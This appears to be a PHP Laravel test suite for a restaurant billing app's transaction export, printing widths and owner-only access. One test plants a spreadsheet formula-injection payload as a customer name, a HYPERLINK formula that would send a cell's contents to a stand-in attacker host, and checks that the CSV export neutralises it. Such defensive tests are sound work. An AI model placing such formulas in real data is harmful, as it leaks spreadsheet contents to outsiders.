<?php

namespace Tests\Feature;

use App\Filament\Pages\DataAndPrinting;
use App\Models\Category;
use App\Models\Customer;
use App\Models\MenuItem;
use App\Models\Order;
use App\Models\OrderItem;
use App\Models\Setting;
use App\Models\User;
use App\Services\TransactionExporter;
use App\Support\PaperSize;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Str;
use Illuminate\Testing\TestResponse;
use Tests\TestCase;

// Exporting the transaction history as CSV or JSON, and printing it at the shop's paper width.
class TransactionExportTest extends TestCase
{
    use RefreshDatabase;

    private function owner(): User
    {
        return User::factory()->create(['role' => 'owner']);
    }

    /** A paid bill with one line, at a given IST date. */
    private function makeOrder(string $paidAt = '2026-08-20 12:00:00', float $total = 100, string $item = 'Paneer Tikka'): Order
    {
        $order = Order::create([
            'uuid' => (string) Str::uuid(), 'type' => 'dine_in', 'channel' => 'store',
            'status' => 'paid', 'payment_mode' => 'cash', 'paid_at' => $paidAt,
            'subtotal' => $total, 'tax' => 0, 'total' => $total,
        ]);

        OrderItem::create([
            'order_id' => $order->id, 'name' => $item, 'unit_price' => $total,
            'gst_rate' => 5, 'qty' => 1, 'line_total' => $total,
        ]);

        return $order;
    }

    private function csvBody(TestResponse $response): string
    {
        ob_start();
        $response->baseResponse->sendContent();

        return (string) ob_get_clean();
    }

    // --- paper size ----------------------------------------------------------

    public function test_paper_size_defaults_to_80mm_for_existing_shops(): void
    {
        // 80mm unless the shop chose otherwise.
        $this->assertSame(PaperSize::Thermal80, Setting::current()->paper_size);
    }

    public function test_receipt_renders_at_the_shops_paper_size(): void
    {
        $order = $this->makeOrder();
        $cashier = User::factory()->create(['role' => 'cashier']);

        Setting::current()->update(['paper_size' => PaperSize::Thermal58->value]);

        $this->actingAs($cashier)
            ->get("/orders/{$order->id}/receipt")
            ->assertSuccessful()
            // 58mm rolls print ~48mm; asserting the printable width, not the nominal roll.
            ->assertSee('--paper-width: 48mm', false)
            ->assertDontSee('--paper-width: 72mm', false);
    }

    public function test_per_print_override_does_not_change_the_stored_default(): void
    {
        $owner = $this->owner();
        $this->makeOrder();

        $this->actingAs($owner)
            ->get('/transactions/print?paper='.PaperSize::A4->value)
            ->assertSuccessful()
            ->assertSee('--paper-width: 210mm', false);

        $this->assertSame(
            PaperSize::Thermal80,
            Setting::current()->fresh()->paper_size,
            'per print override is not persisted'
        );
    }

    public function test_unknown_paper_override_falls_back_rather_than_erroring(): void
    {
        // A stale bookmark or hand-edited query string must not 500 mid-service.
        $owner = $this->owner();

        $this->actingAs($owner)
            ->get('/transactions/print?paper=a3')
            ->assertSuccessful()
            ->assertSee('--paper-width: 72mm', false);
    }

    public function test_kot_renders_at_the_shops_paper_size(): void
    {
        // The kitchen ticket uses the same paper component as the receipt.
        $order = $this->makeOrder();
        $cashier = User::factory()->create(['role' => 'cashier']);

        Setting::current()->update(['paper_size' => PaperSize::Thermal58->value]);

        $this->actingAs($cashier)
            ->withoutExceptionHandling()
            ->get("/orders/{$order->id}/kot")
            ->assertSuccessful()
            ->assertSee('--paper-width: 48mm', false);
    }

    // --- scope ---------------------------------------------------------------

    public function test_export_contains_exactly_the_selected_orders(): void
    {
        $wanted = $this->makeOrder(item: 'Selected Dish');
        $this->makeOrder(item: 'Unselected Dish');

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=csv&ids='.$wanted->id)
                ->assertSuccessful()
        );

        $this->assertStringContainsString('Selected Dish', $body);
        $this->assertStringNotContainsString('Unselected Dish', $body);
    }

    public function test_filtered_export_includes_offpage_matches(): void
    {
        // 30 bills is more than one table page; a date-range export must return
        // every match, not just what the owner can currently see.
        foreach (range(1, 30) as $i) {
            $this->makeOrder('2026-08-20 10:00:00', 10.0, "Dish {$i}");
        }
        $this->makeOrder('2026-07-01 10:00:00', 10.0, 'Out Of Range');

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=csv&from=2026-08-01&to=2026-08-31')
                ->assertSuccessful()
        );

        $this->assertStringContainsString('"Dish 1"', $body);
        $this->assertStringContainsString('"Dish 30"', $body);
        $this->assertStringNotContainsString('Out Of Range', $body);
    }

    // --- format --------------------------------------------------------------

    public function test_csv_export_has_a_header_and_one_row_per_order(): void
    {
        $this->makeOrder(item: 'Dish One');
        $this->makeOrder(item: 'Dish Two');

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=csv')
                ->assertSuccessful()
        );

        $lines = array_values(array_filter(explode("\n", trim($body))));

        $this->assertStringContainsString('bill_no', $lines[0]);
        $this->assertStringContainsString('item_name', $lines[0]);
        $this->assertCount(3, $lines, 'header + one line per order item');
    }

    public function test_csv_neutralises_spreadsheet_formulas_from_storefront_input(): void
    {
        // Customer names come from the public storefront; item names from staff.
        $order = $this->makeOrder(item: '+SUM(1,2)');
        $c = Customer::create(['name' => '=HYPERLINK("https://evil.example/?d="&A1,"x")', 'phone' => '9876543210']);
        $order->update(['customer_id' => $c->id]);

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=csv')
                ->assertSuccessful()
        );

        $rows = array_map('str_getcsv', array_values(array_filter(explode("\n", trim($body)))));
        $cells = array_merge(...array_slice($rows, 1));

        $this->assertContains("'=HYPERLINK(\"https://evil.example/?d=\"&A1,\"x\")", $cells, 'csv formula neutralised');
        $this->assertContains("'+SUM(1,2)", $cells);
        foreach ($cells as $cell) {
            $this->assertDoesNotMatchRegularExpression('/^[=+\-@\t\r]/', (string) $cell, 'no cell may start a formula');
        }
    }

    public function test_json_export_is_one_object_per_line(): void
    {
        $this->makeOrder(item: 'Dish One');
        $this->makeOrder(item: 'Dish Two');

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=json')
                ->assertSuccessful()
        );

        $lines = array_values(array_filter(explode("\n", trim($body))));
        $this->assertCount(2, $lines);

        $first = json_decode($lines[0], true);
        $this->assertIsArray($first, 'each line must parse independently');
        $this->assertSame('Dish One', $first['items'][0]['name']);
    }

    public function test_export_keeps_snapshot_name_and_price_after_menu_item_deleted(): void
    {
        // The whole point of an archive: a bill from last year must still show
        // what was actually sold, even though the menu has moved on.
        $category = Category::create(['name' => 'Mains', 'is_active' => true]);
        $menuItem = MenuItem::create([
            'category_id' => $category->id, 'name' => 'Old Name',
            'price' => 250, 'gst_rate' => 5, 'is_active' => true,
        ]);

        $order = Order::create([
            'uuid' => (string) Str::uuid(), 'type' => 'dine_in', 'channel' => 'store',
            'status' => 'paid', 'payment_mode' => 'cash', 'paid_at' => now(),
            'subtotal' => 250, 'tax' => 0, 'total' => 250,
        ]);

        OrderItem::create([
            'order_id' => $order->id, 'menu_item_id' => $menuItem->id,
            'name' => 'Name At Sale Time', 'unit_price' => 250,
            'gst_rate' => 5, 'qty' => 1, 'line_total' => 250,
        ]);

        $menuItem->delete();

        // The foreign key is nulled, so the line survives without its menu item.
        $this->assertNull($order->items()->first()->menu_item_id);

        $body = $this->csvBody(
            $this->actingAs($this->owner())
                ->get('/transactions/export?format=csv')
                ->assertSuccessful()
        );

        $this->assertStringContainsString('Name At Sale Time', $body);
        $this->assertStringContainsString('250', $body);
    }

    public function test_streaming_crosses_chunk_boundaries_without_dropping_rows(): void
    {
        // A tiny chunk forces the read loop to run several times: a wrong chunkById key would
        // silently lose rows.
        foreach (range(1, 7) as $i) {
            $this->makeOrder('2026-08-20 10:00:00', 10.0, "Chunked {$i}");
        }

        $exporter = new TransactionExporter(chunk: 2);

        ob_start();
        $exporter->stream(Order::query(), 'csv', 'x.csv')->sendContent();

        $body = (string) ob_get_clean();

        foreach (range(1, 7) as $i) {
            $this->assertStringContainsString("\"Chunked {$i}\"", $body, "row {$i} was dropped across a chunk boundary");
        }

        $lines = array_values(array_filter(explode('
', trim($body))));
        $this->assertCount(8, $lines, 'header + 7 rows, no duplicates from re-reading a chunk');
    }

    // --- owner panel page ----------------------------------------------------

    // The dashboard 500 shipped because no test ever asked Filament to build a
    // page end to end. Not repeating that for a page added in the same repo.
    public function test_data_and_printing_page_renders_for_the_owner(): void
    {
        $this->actingAs($this->owner())
            ->withoutExceptionHandling()
            ->get('/admin/data-and-printing')
            ->assertSuccessful()
            ->assertSee('58mm thermal')
            ->assertSee('80mm thermal');
    }

    public function test_owner_page_range_params_drive_the_export_url(): void
    {
        // The page's date inputs are the only owner-reachable way to export a
        // range, so a broken mapping here means the feature does not exist.
        $page = new DataAndPrinting;
        $page->from = '2026-08-01';
        $page->to = '2026-08-31';

        $this->assertSame(
            ['from' => '2026-08-01', 'to' => '2026-08-31', 'format' => 'csv'],
            $page->rangeParams(['format' => 'csv'])
        );

        // Junk in the date inputs must drop out rather than reach the URL.
        $page->from = 'not-a-date';
        $page->to = null;
        $this->assertSame(['format' => 'csv'], $page->rangeParams(['format' => 'csv']));
    }

    public function test_data_and_printing_page_is_hidden_from_non_owners(): void
    {
        $cashier = User::factory()->create(['role' => 'cashier']);

        $this->actingAs($cashier)
            ->get('/admin/data-and-printing')
            ->assertForbidden();
    }

    // --- authorisation -------------------------------------------------------

    public function test_non_owner_cannot_export_transactions(): void
    {
        $cashier = User::factory()->create(['role' => 'cashier']);

        // EnsureRole sends a wrong-role user to their own home screen rather
        // than 403. What matters is that they never receive the data.
        $this->actingAs($cashier)
            ->get('/transactions/export?format=csv')
            ->assertRedirect()
            ->assertHeaderMissing('Content-Disposition');
    }

    public function test_non_owner_cannot_print_transactions(): void
    {
        $waiter = User::factory()->create(['role' => 'waiter']);

        $response = $this->actingAs($waiter)->get('/transactions/print');

        $response->assertRedirect();
        $this->assertStringNotContainsString('Transaction report', $response->getContent());
    }

    public function test_guest_cannot_export_transactions(): void
    {
        $this->get('/transactions/export?format=csv')
            ->assertRedirect();
    }
}
